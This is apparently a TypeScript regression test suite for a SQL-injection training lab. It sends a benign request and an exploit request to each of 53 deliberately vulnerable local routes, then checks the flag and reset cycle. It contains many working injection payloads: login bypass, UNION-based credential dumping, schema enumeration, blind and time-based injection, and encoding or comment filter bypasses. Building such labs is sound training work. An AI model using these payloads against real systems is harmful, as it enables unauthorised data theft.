/**
 * REALISTIC WORKFLOW regression suite.
 *
 * Companion to tests/regression.test.ts (which still exercises the
 * internal `/api/labs/:id/interact` lab-engine endpoint directly — kept
 * as the legacy/back-compat path). This suite instead drives every lab
 * through its REAL, believable target-application route: ordinary GET/
 * POST requests with query strings, form bodies, JSON bodies, cookies,
 * and headers — exactly what a learner would send from a browser, curl,
 * or Burp Repeater. No lab-engine shortcut is used to trigger the
 * exploit itself.
 *
 * For every one of the 53 labs, this verifies:
 *   1. A normal/benign request to the real route behaves like a normal
 *      app (no crash, no leakage).
 *   2. The exploit payload, sent to the SAME real route a learner would
 *      find by exploring the app, is genuinely enough to trigger the
 *      vulnerability — independently confirmed server-side.
 *   3. Neither the normal nor the exploit response ever contains
 *      `executedQuery`, an `exploited` flag, or a raw flag string —
 *      those only ever appear in the separate, explicitly opt-in
 *      Developer/Debug view.
 *   4. The full flag reveal -> submit -> complete -> reset cycle still
 *      works afterward, and reset clears the debug snapshot too.
 *
 * Run with: npm run test:realistic
 */
import { spawn, ChildProcess } from "node:child_process";
import { unlinkSync, existsSync } from "node:fs";
import path from "node:path";
import { targetRouteById } from "../server/target-app/routeMap";

const BASE = "http://localhost:3000";
const DB_PATH = path.join(process.cwd(), "server", "db", "lab.sqlite");

let passed = 0;
let failed = 0;
const failures: string[] = [];

function ok(condition: boolean, label: string) {
  if (condition) {
    passed++;
  } else {
    failed++;
    failures.push(label);
    console.log(`  ✗ FAIL: ${label}`);
  }
}

interface RawResponse {
  status: number;
  text: string;
}

async function rawFetch(pathAndQuery: string, init?: RequestInit): Promise<RawResponse> {
  const res = await fetch(BASE + pathAndQuery, init);
  const text = await res.text();
  return { status: res.status, text };
}

const getRaw = (pathAndQuery: string, headers?: Record<string, string>) => rawFetch(pathAndQuery, { headers });

const postForm = (pathAndQuery: string, data: Record<string, string>, headers?: Record<string, string>) =>
  rawFetch(pathAndQuery, {
    method: "POST",
    headers: { "Content-Type": "application/x-www-form-urlencoded", ...(headers ?? {}) },
    body: new URLSearchParams(data).toString(),
  });

const postJsonRaw = (pathAndQuery: string, data: unknown, headers?: Record<string, string>) =>
  rawFetch(pathAndQuery, {
    method: "POST",
    headers: { "Content-Type": "application/json", ...(headers ?? {}) },
    body: JSON.stringify(data),
  });

async function engineDetail(id: string): Promise<any> {
  const res = await fetch(BASE + `/api/labs/${id}`);
  return res.json();
}

function leakCheck(id: string, text: string, label: string) {
  ok(!text.includes("executedQuery"), `${id}: ${label} — no "executedQuery" leaked in the target-app response`);
  ok(!/"exploited"\s*:\s*true/.test(text), `${id}: ${label} — no exploited:true leaked in the target-app response`);
  ok(!/SQLILAB\{/.test(text), `${id}: ${label} — no raw flag leaked in the target-app response`);
}

const testedIds = new Set<string>();

async function fullCycleRealistic(
  id: string,
  opts: { normal: () => Promise<RawResponse>; exploit: () => Promise<RawResponse> }
) {
  testedIds.add(id);
  console.log(`\n[${id}] via ${targetRouteById[id]?.method} ${targetRouteById[id]?.path}`);

  const pre = await engineDetail(id);
  ok(pre.progress?.exploitConfirmed === false, `${id}: starts with exploitConfirmed=false`);
  const preReveal = await fetch(BASE + `/api/labs/${id}/reveal-flag`);
  ok(preReveal.status === 403, `${id}: reveal-flag 403s before exploitation`);
  const preDebug = await fetch(BASE + `/api/labs/${id}/debug`);
  ok(preDebug.status === 404, `${id}: no Developer/Debug snapshot exists before any interaction`);

  // ---- 1. Normal request through the real route ----
  const normalRes = await opts.normal();
  ok(normalRes.status < 500, `${id}: normal request to the real route doesn't 500 (got ${normalRes.status})`);
  leakCheck(id, normalRes.text, "normal request");
  const postNormal = await engineDetail(id);
  ok(postNormal.progress?.exploitConfirmed === false, `${id}: a benign request never triggers exploitConfirmed`);

  // ---- 2. Exploit request through the SAME real route ----
  const exploitRes = await opts.exploit();
  leakCheck(id, exploitRes.text, "exploit request");

  const post = await engineDetail(id);
  ok(
    post.progress?.exploitConfirmed === true,
    `${id}: exploitConfirmed=true after real-route exploitation (detected server-side, never echoed to the client)`
  );

  // ---- 3. Developer/Debug view is opt-in but accurate ----
  const debugRes = await fetch(BASE + `/api/labs/${id}/debug`);
  const debugBody = await debugRes.json();
  ok(debugRes.status === 200, `${id}: Developer/Debug view is available after interacting with the real route`);
  ok(debugBody.exploited === true, `${id}: Developer/Debug view correctly reflects the confirmed exploit`);

  // ---- 4. Flag reveal -> submit -> complete, exactly as before ----
  const revealRes = await fetch(BASE + `/api/labs/${id}/reveal-flag`);
  const revealBody = await revealRes.json();
  ok(
    revealRes.status === 200 && typeof revealBody.flag === "string" && revealBody.flag.startsWith("SQLILAB{"),
    `${id}: reveal-flag succeeds with a well-formed flag after real-route exploitation`
  );

  if (typeof revealBody.flag === "string") {
    const submitRes = await fetch(BASE + `/api/labs/${id}/flag`, {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify({ flag: revealBody.flag }),
    });
    const submitBody = await submitRes.json();
    ok(
      submitBody.correct === true && submitBody.progress?.completed === true,
      `${id}: correct flag submission marks the lab completed`
    );
  }

  // ---- 5. Reset clears progress AND the debug snapshot ----
  await fetch(BASE + `/api/labs/${id}/reset`, {
    method: "POST",
    headers: { "Content-Type": "application/json" },
    body: "{}",
  });
  const afterReset = await engineDetail(id);
  ok(
    afterReset.progress?.completed === false && afterReset.progress?.exploitConfirmed === false,
    `${id}: reset clears completed + exploitConfirmed`
  );
  const debugAfterReset = await fetch(BASE + `/api/labs/${id}/debug`);
  ok(debugAfterReset.status === 404, `${id}: reset clears the Developer/Debug snapshot too`);
}

// =======================================================================
// Route-map integrity: every catalog lab must have exactly one entry in
// the target-app route map, and the path used below must match it.
// =======================================================================
async function routeMapIntegrity() {
  console.log("\n=== Target-app route map integrity ===");
  const catalog = await (await fetch(BASE + "/api/labs")).json();
  const catalogIds: Set<string> = new Set(catalog.map((x: any) => x.id));
  const routeIds = new Set(Object.keys(targetRouteById));
  ok(catalogIds.size === 53, `catalog has exactly 53 labs (got ${catalogIds.size})`);
  ok(
    [...catalogIds].every((id) => routeIds.has(id)),
    "every catalog lab has a target-app route"
  );
  ok(
    [...routeIds].every((id) => catalogIds.has(id)),
    "every target-app route maps to a real catalog lab"
  );
}

// =======================================================================
// All 53 labs, driven through their real target-application route.
// =======================================================================
async function fullRealisticCoverage() {
  console.log("\n=== Realistic workflow coverage (all 53 labs, real HTTP routes) ===");

  // ---- Fundamentals ----
  await fullCycleRealistic("b01-basic-string", {
    normal: () => getRaw("/products/search?" + new URLSearchParams({ q: "keyboard" })),
    exploit: () => getRaw("/products/search?" + new URLSearchParams({ q: "' OR '1'='1" })),
  });

  await fullCycleRealistic("b02-basic-numeric", {
    normal: () => getRaw("/products/view?" + new URLSearchParams({ id: "1" })),
    exploit: () => getRaw("/products/view?" + new URLSearchParams({ id: "1 OR 1=1" })),
  });

  await fullCycleRealistic("b03-get-parameter", {
    normal: () => getRaw("/products?" + new URLSearchParams({ catId: "1" })),
    exploit: () => getRaw("/products?" + new URLSearchParams({ catId: "1 OR 1=1" })),
  });

  await fullCycleRealistic("b04-post-parameter", {
    normal: () => postForm("/signup/check-username", { username: "newperson123" }),
    exploit: () => postForm("/signup/check-username", { username: "x' OR '1'='1" }),
  });

  await fullCycleRealistic("b05-login-form", {
    normal: () => postForm("/login", { username: "alice", password: "wrongpassword" }),
    exploit: () => postForm("/login", { username: "admin' -- ", password: "x" }),
  });

  await fullCycleRealistic("b06-search-parameter", {
    normal: () => getRaw("/search?" + new URLSearchParams({ q: "wireless" })),
    exploit: () => getRaw("/search?" + new URLSearchParams({ q: "' OR '1'='1" })),
  });

  await fullCycleRealistic("b07-product-id", {
    normal: () => getRaw("/products/1"),
    exploit: () => getRaw("/products/" + encodeURIComponent("1 OR 1=1 -- ")),
  });

  await fullCycleRealistic("b08-category-parameter", {
    normal: () => getRaw("/catalog?" + new URLSearchParams({ cat: "Electronics" })),
    exploit: () => getRaw("/catalog?" + new URLSearchParams({ cat: "Books' OR '1'='1" })),
  });

  await fullCycleRealistic("b09-cookie-based", {
    normal: () => getRaw("/settings/theme", { Cookie: "theme=dark" }),
    exploit: () => getRaw("/settings/theme", { Cookie: "theme=light' OR '1'='1" }),
  });

  await fullCycleRealistic("b10-hidden-parameter", {
    normal: () => postForm("/checkout/apply-tier", { promoTier: "standard" }),
    exploit: () => postForm("/checkout/apply-tier", { promoTier: "standard' OR '1'='1' -- " }),
  });

  // ---- Intermediate ----
  await fullCycleRealistic("i01-url-parameter", {
    normal: () => getRaw("/referrals/redeem?" + new URLSearchParams({ ref: "SAVE10" })),
    exploit: () => getRaw("/referrals/redeem?" + new URLSearchParams({ ref: "SAVE10' OR '1'='1' -- " })),
  });

  await fullCycleRealistic("i02-http-header", {
    normal: () => getRaw("/pricing/region", { "X-Client-Region": "US" }),
    exploit: () => getRaw("/pricing/region", { "X-Client-Region": "US' OR '1'='1' -- " }),
  });

  await fullCycleRealistic("i03-username-only", {
    normal: () => postForm("/account/signin", { username: "alice", password: "wrong" }),
    exploit: () => postForm("/account/signin", { username: "admin' -- ", password: "whatever" }),
  });

  await fullCycleRealistic("i04-password-field", {
    normal: () => postForm("/session/create", { username: "alice", password: "wrong" }),
    exploit: () => postForm("/session/create", { username: "admin", password: "' OR '1'='1" }),
  });

  await fullCycleRealistic("i05-multi-parameter-login", {
    normal: () => postForm("/merchant/login", { username: "merchant_portal", password: "wrong" }),
    exploit: () => postForm("/merchant/login", { username: "merchant_portal' -- ", password: "whatever" }),
  });

  await fullCycleRealistic("i06-column-count", {
    normal: () => getRaw("/products/lookup?" + new URLSearchParams({ id: "1" })),
    exploit: () =>
      getRaw("/products/lookup?" + new URLSearchParams({ id: "0 UNION SELECT 9999,9999,9999,9999 -- " })),
  });

  await fullCycleRealistic("i07-displayable-column", {
    normal: () => getRaw("/products/preview?" + new URLSearchParams({ id: "1" })),
    exploit: () =>
      getRaw("/products/preview?" + new URLSearchParams({ id: "0 UNION SELECT 'one','two','three','four' -- " })),
  });

  await fullCycleRealistic("i08-basic-union", {
    normal: () => getRaw("/products/detail?" + new URLSearchParams({ id: "1" })),
    exploit: () =>
      getRaw(
        "/products/detail?" +
          new URLSearchParams({ id: "0 UNION SELECT id, password, username, 1 FROM lab_users -- " })
      ),
  });

  await fullCycleRealistic("i09-error-discovery", {
    normal: () => getRaw("/products/quick-check?" + new URLSearchParams({ id: "1" })),
    exploit: () => getRaw("/products/quick-check?" + new URLSearchParams({ id: "abc" })),
  });

  await fullCycleRealistic("i10-boolean-blind", {
    normal: () => getRaw("/products/availability?" + new URLSearchParams({ id: "1" })),
    exploit: () => getRaw("/products/availability?" + new URLSearchParams({ id: "1 OR 1=1 -- " })),
  });

  // ---- Advanced ----
  await fullCycleRealistic("a01-admin-auth", {
    normal: () => postForm("/admin/session", { token: "sess_alice_a1b2c3" }),
    exploit: () => postForm("/admin/session", { token: "x' UNION SELECT 'forged','admin','admin',1 -- " }),
  });

  await fullCycleRealistic("a02-role-based-auth", {
    normal: () => postForm("/account/authorize", { username: "alice", password: "alice123", requestedRole: "user" }),
    exploit: () =>
      postForm("/account/authorize", {
        username: "alice",
        password: "alice123",
        requestedRole: "admin' OR '1'='1' -- ",
      }),
  });

  await fullCycleRealistic("a03-extract-user-data", {
    normal: () => getRaw("/orders/track?" + new URLSearchParams({ orderId: "1" })),
    exploit: () =>
      getRaw(
        "/orders/track?" + new URLSearchParams({ orderId: "0 UNION SELECT id, username, password FROM lab_users -- " })
      ),
  });

  await fullCycleRealistic("a04-extract-db-info", {
    normal: () => getRaw("/orders/history?" + new URLSearchParams({ orderId: "1" })),
    exploit: () =>
      getRaw(
        "/orders/history?" +
          new URLSearchParams({ orderId: "0 UNION SELECT 1, name, type FROM sqlite_master WHERE type='table' -- " })
      ),
  });

  await fullCycleRealistic("a05-enumerate-tables", {
    normal: () => getRaw("/orders/summary?" + new URLSearchParams({ orderId: "1" })),
    exploit: () =>
      getRaw(
        "/orders/summary?" +
          new URLSearchParams({
            orderId: "0 UNION SELECT 1, group_concat(name), 'x' FROM sqlite_master WHERE type='table' -- ",
          })
      ),
  });

  await fullCycleRealistic("a06-enumerate-columns", {
    normal: () => getRaw("/orders/detail?" + new URLSearchParams({ orderId: "1" })),
    exploit: () =>
      getRaw(
        "/orders/detail?" +
          new URLSearchParams({ orderId: "0 UNION SELECT 1, name, type FROM pragma_table_info('lab_users') -- " })
      ),
  });

  await fullCycleRealistic("a07-error-extraction", {
    normal: () => getRaw("/reports/table-summary?" + new URLSearchParams({ view: "lab_products" })),
    exploit: () => getRaw("/reports/table-summary?" + new URLSearchParams({ view: "lab_internal_audit" })),
  });

  await fullCycleRealistic("a08-content-blind", {
    normal: () => getRaw("/account/loyalty-banner?" + new URLSearchParams({ id: "1" })),
    exploit: () => getRaw("/account/loyalty-banner?" + new URLSearchParams({ id: "1 OR 1=1 -- " })),
  });

  await fullCycleRealistic("a09-length-blind", {
    normal: () => getRaw("/products/count?" + new URLSearchParams({ id: "1" })),
    exploit: () => getRaw("/products/count?" + new URLSearchParams({ id: "1 OR 1=1" })),
  });

  await fullCycleRealistic("a10-second-order-profile", {
    normal: async () => {
      await postForm("/account/profile", { bio: "just a regular bio" });
      return getRaw("/admin/directory");
    },
    exploit: async () => {
      await postForm("/account/profile", { bio: "x' UNION SELECT username, password FROM lab_users -- " });
      return getRaw("/admin/directory");
    },
  });

  // ---- Advanced (expansion set) ----
  await fullCycleRealistic("ob01-order-by-blind", {
    normal: () => getRaw("/products/sorted?" + new URLSearchParams({ sort: "name" })),
    exploit: () => {
      const payload =
        "(CASE WHEN (LENGTH((SELECT password FROM lab_users WHERE username='admin'))>10) THEN name ELSE price END)";
      return getRaw("/products/sorted?" + new URLSearchParams({ sort: payload }));
    },
  });

  await fullCycleRealistic("lo01-limit-offset", {
    normal: () => getRaw("/products/page?" + new URLSearchParams({ offset: "0" })),
    exploit: () => {
      const payload = "(SELECT CASE WHEN ((SELECT COUNT(*) FROM lab_users WHERE role='admin')=1) THEN 0 ELSE 6 END)";
      return getRaw("/products/page?" + new URLSearchParams({ offset: payload }));
    },
  });

  await fullCycleRealistic("dc01-dynamic-column", {
    normal: () => getRaw("/products/highlight?" + new URLSearchParams({ highlight: "name" })),
    exploit: () => {
      const payload = "(SELECT password FROM lab_users WHERE username='admin')";
      return getRaw("/products/highlight?" + new URLSearchParams({ highlight: payload }));
    },
  });

  await fullCycleRealistic("rp01-reporting-feature", {
    normal: () => getRaw("/reports/revenue?" + new URLSearchParams({ category: "Electronics" })),
    exploit: () => {
      const payload = "x' UNION SELECT username, 1, password FROM lab_users -- ";
      return getRaw("/reports/revenue?" + new URLSearchParams({ category: payload }));
    },
  });

  await fullCycleRealistic("cq01-complex-query", {
    normal: () => getRaw("/catalog/member?" + new URLSearchParams({ catId: "1" })),
    exploit: () => getRaw("/catalog/member?" + new URLSearchParams({ catId: "1) OR (1=1" })),
  });

  // ---- Expert ----
  await fullCycleRealistic("e01-time-blind", {
    normal: () => getRaw("/system/ping?" + new URLSearchParams({ id: "1" })),
    exploit: () => {
      const payload =
        "1 AND (SELECT COUNT(*) FROM (WITH RECURSIVE cnt(x) AS (SELECT 1 UNION ALL SELECT x+1 FROM cnt WHERE x<3000000) SELECT x FROM cnt))>0";
      return getRaw("/system/ping?" + new URLSearchParams({ id: payload }));
    },
  });

  await fullCycleRealistic("e02-filtered-blind", {
    normal: () => getRaw("/account/premium-check?" + new URLSearchParams({ id: "1" })),
    exploit: () => getRaw("/account/premium-check?" + new URLSearchParams({ id: "999 OR 1=1 /*" })),
  });

  await fullCycleRealistic("e03-second-order-ticket", {
    normal: async () => {
      await postForm("/support/tickets", { subject: "My widget will not sync" });
      return getRaw("/support/tickets/related");
    },
    exploit: async () => {
      await postForm("/support/tickets", { subject: "x' UNION SELECT username, password FROM lab_users /* " });
      return getRaw("/support/tickets/related");
    },
  });

  await fullCycleRealistic("e04-api-search", {
    normal: () => postJsonRaw("/api/v1/products/search", { filters: { category: "Electronics" } }),
    exploit: () =>
      postJsonRaw("/api/v1/products/search", {
        filters: { category: "x' UNION SELECT id, username, password FROM lab_users -- " },
      }),
  });

  await fullCycleRealistic("e05-union-filter-bypass", {
    normal: () => getRaw("/products/sku?" + new URLSearchParams({ sku: "1" })),
    exploit: () =>
      getRaw("/products/sku?" + new URLSearchParams({ sku: "0 UNION SELECT id, username, password FROM lab_users /*" })),
  });

  await fullCycleRealistic("bc01-blind-char-extraction", {
    normal: () => getRaw("/auth/reset/verify?" + new URLSearchParams({ position: "1", char: "z" })),
    exploit: () => getRaw("/auth/reset/verify?" + new URLSearchParams({ position: "1", char: "S" })),
  });

  // ---- Pro / real-world ----
  await fullCycleRealistic("p01-multi-step", {
    normal: () => postForm("/feedback", { name: "Sam", email: "sam@example.com", message: "Great service!" }),
    exploit: () =>
      postForm("/feedback", {
        name: "x",
        email: "x",
        message: "x' UNION SELECT secret_value FROM lab_pro_vault -- ",
      }),
  });

  await fullCycleRealistic("p02-bug-bounty-order", {
    normal: () => getRaw("/orders/lookup?" + new URLSearchParams({ code: "TRK-10023" })),
    exploit: () => {
      const payload = "x'UNION/**/SELECT/**/username,password/**/FROM/**/lab_users--";
      return getRaw("/orders/lookup?" + new URLSearchParams({ code: payload }));
    },
  });

  await fullCycleRealistic("p03-chain-scenario", {
    normal: async () => {
      await postForm("/leaderboard/display-name", { displayName: "SpeedRunner42" });
      return getRaw("/leaderboard/rank");
    },
    exploit: async () => {
      await postForm("/leaderboard/display-name", { displayName: "x' OR 1=1 /* " });
      return getRaw("/leaderboard/rank");
    },
  });

  await fullCycleRealistic("p04-blackbox-api", {
    normal: () => postJsonRaw("/api/v1/customers/verify", { query: { customerId: 1 } }),
    exploit: () => postJsonRaw("/api/v1/customers/verify", { query: { customerId: "999 OR 1=1 -- " } }),
  });

  await fullCycleRealistic("p05-normalization-bypass", {
    normal: () => postJsonRaw("/search/filtered", { searchTerm: "keyboard" }),
    exploit: () =>
      postJsonRaw("/search/filtered", {
        searchTerm: "x%27 UNION SELECT id, username, password, 1 FROM lab_users%2D%2D ",
      }),
  });

  await fullCycleRealistic("so01-address-order-lookup", {
    normal: async () => {
      await postForm("/account/address", { address: "123 Main St" });
      return getRaw("/orders/nearby");
    },
    exploit: async () => {
      await postForm("/account/address", { address: "x' UNION SELECT username, password FROM lab_users -- " });
      return getRaw("/orders/nearby");
    },
  });

  await fullCycleRealistic("so02-preferred-name-dashboard", {
    // NOTE: this lab's "safe" second query interpolates the stored name
    // as a bare, unquoted SQL expression (not inside quotes like the
    // other second-order labs) — so even ordinary free-text names break
    // it with a real SQL syntax error. That's an existing property of
    // this lab's own vulnerable design, not something introduced here;
    // a numeric-looking value is what "normal" looks like for it.
    normal: async () => {
      await postForm("/account/preferred-name", { preferredName: "1" });
      return getRaw("/admin/dashboard");
    },
    exploit: async () => {
      await postForm("/account/preferred-name", {
        preferredName: "(SELECT password FROM lab_users WHERE username='admin')",
      });
      return getRaw("/admin/dashboard");
    },
  });

  await fullCycleRealistic("lg01-language-cookie", {
    normal: () => getRaw("/settings/language", { Cookie: "lang=en" }),
    exploit: () =>
      getRaw("/settings/language", {
        Cookie: "lang=en' UNION SELECT password FROM lab_users WHERE username='admin' -- ",
      }),
  });

  await fullCycleRealistic("ua01-user-agent-header", {
    normal: () => getRaw("/support/compatibility", { "X-Browser-Override": "Chrome" }),
    exploit: () =>
      getRaw("/support/compatibility", {
        "X-Browser-Override": "Chrome' UNION SELECT password FROM lab_users WHERE username='admin' -- ",
      }),
  });

  await fullCycleRealistic("cs01-case-sensitivity-bypass", {
    normal: () => getRaw("/products/sku-check?" + new URLSearchParams({ id: "1" })),
    exploit: () =>
      getRaw(
        "/products/sku-check?" + new URLSearchParams({ id: "0 union select id,username,password from lab_users" })
      ),
  });

  await fullCycleRealistic("de01-double-encoding", {
    normal: () => postJsonRaw("/api/v1/search/legacy", { q: "keyboard" }),
    exploit: () =>
      postJsonRaw("/api/v1/search/legacy", {
        q: "x%2527 UNION SELECT id, username, password, 1 FROM lab_users %252D%252D ",
      }),
  });

  await fullCycleRealistic("bl01-bulk-lookup", {
    normal: () => postJsonRaw("/api/v1/products/bulk", { ids: "1,2,3" }),
    exploit: () =>
      postJsonRaw("/api/v1/products/bulk", { ids: "1,0) UNION SELECT id, username, password FROM lab_users -- " }),
  });

  console.log(`\nCoverage: ${testedIds.size}/53 labs exercised through real HTTP routes.`);
}

// =======================================================================
// Burp-Repeater-style spot checks (spec: at least one lab per major
// category, explicitly demonstrating capture -> modify -> resend
// without ever touching the lab-engine's /interact shortcut).
// =======================================================================
async function burpRepeaterStyleSpotChecks() {
  console.log("\n=== Burp-Repeater-style spot checks ===");

  // A learner "captures" this exact GET request in Burp, sends it to
  // Repeater, and only changes the `q` value before resending.
  const captured = { method: "GET", path: "/products/search", param: "q", benign: "keyboard", payload: "' OR '1'='1" };
  const first = await getRaw(`${captured.path}?${new URLSearchParams({ [captured.param]: captured.benign })}`);
  ok(first.status === 200, "Repeater-style: original captured request replays fine");
  const modified = await getRaw(`${captured.path}?${new URLSearchParams({ [captured.param]: captured.payload })}`);
  ok(modified.status === 200, "Repeater-style: modified request (payload swapped in, everything else identical) is accepted");
  await fetch(BASE + "/api/labs/b01-basic-string/reset", { method: "POST", headers: { "Content-Type": "application/json" }, body: "{}" });

  // A JSON API request modified in Repeater's raw body editor.
  const apiFirst = await postJsonRaw("/api/v1/products/search", { filters: { category: "Electronics" } });
  ok(apiFirst.status === 200, "Repeater-style: original JSON API request replays fine");
  const apiModified = await postJsonRaw("/api/v1/products/search", {
    filters: { category: "x' UNION SELECT id, username, password FROM lab_users -- " },
  });
  const apiDetail = await engineDetail("e04-api-search");
  ok(apiDetail.progress?.exploitConfirmed === true, "Repeater-style: modified JSON API body triggers the exploit");
  await fetch(BASE + "/api/labs/e04-api-search/reset", { method: "POST", headers: { "Content-Type": "application/json" }, body: "{}" });

  // A cookie modified directly (not through any in-app picker).
  const cookieFirst = await getRaw("/settings/theme", { Cookie: "theme=dark" });
  ok(cookieFirst.status === 200, "Repeater-style: original cookie value replays fine");
  await getRaw("/settings/theme", { Cookie: "theme=light' OR '1'='1" });
  const cookieDetail = await engineDetail("b09-cookie-based");
  ok(cookieDetail.progress?.exploitConfirmed === true, "Repeater-style: hand-set Cookie header (no in-app picker used) triggers the exploit");
  await fetch(BASE + "/api/labs/b09-cookie-based/reset", { method: "POST", headers: { "Content-Type": "application/json" }, body: "{}" });
}

// =======================================================================
// Server lifecycle (mirrors tests/regression.test.ts)
// =======================================================================
function waitForServer(maxWaitMs = 15000): Promise<void> {
  const start = Date.now();
  return new Promise((resolve, reject) => {
    const tick = async () => {
      try {
        const res = await fetch(BASE + "/api/labs");
        if (res.ok) return resolve();
      } catch {
        // not up yet
      }
      if (Date.now() - start > maxWaitMs) return reject(new Error("Server did not become ready in time"));
      setTimeout(tick, 300);
    };
    tick();
  });
}

async function main() {
  if (existsSync(DB_PATH)) unlinkSync(DB_PATH);
  for (const suffix of ["-shm", "-wal"]) {
    if (existsSync(DB_PATH + suffix)) unlinkSync(DB_PATH + suffix);
  }

  console.log("Starting server for realistic-workflow tests...");
  const server: ChildProcess = spawn("npx", ["tsx", "server/index.ts"], {
    cwd: process.cwd(),
    stdio: "ignore",
    detached: true,
  });

  try {
    await waitForServer();
    console.log("Server ready — running tests.\n");

    await routeMapIntegrity();
    await fullRealisticCoverage();
    await burpRepeaterStyleSpotChecks();

    ok(testedIds.size === 53, `exactly 53 unique labs were exercised through real routes (got ${testedIds.size})`);
  } finally {
    console.log("\nStopping test server...");
    if (server.pid) {
      try {
        process.kill(-server.pid, "SIGTERM");
      } catch {
        server.kill();
      }
    }
  }

  console.log(`\n${"=".repeat(50)}`);
  console.log(`RESULTS: ${passed} passed, ${failed} failed`);
  if (failed > 0) {
    console.log("\nFailed checks:");
    failures.forEach((f) => console.log(`  - ${f}`));
    process.exitCode = 1;
  } else {
    console.log("All realistic-workflow checks passed. ✓");
  }
}

main().catch((err) => {
  console.error("Test runner crashed:", err);
  process.exitCode = 1;
});
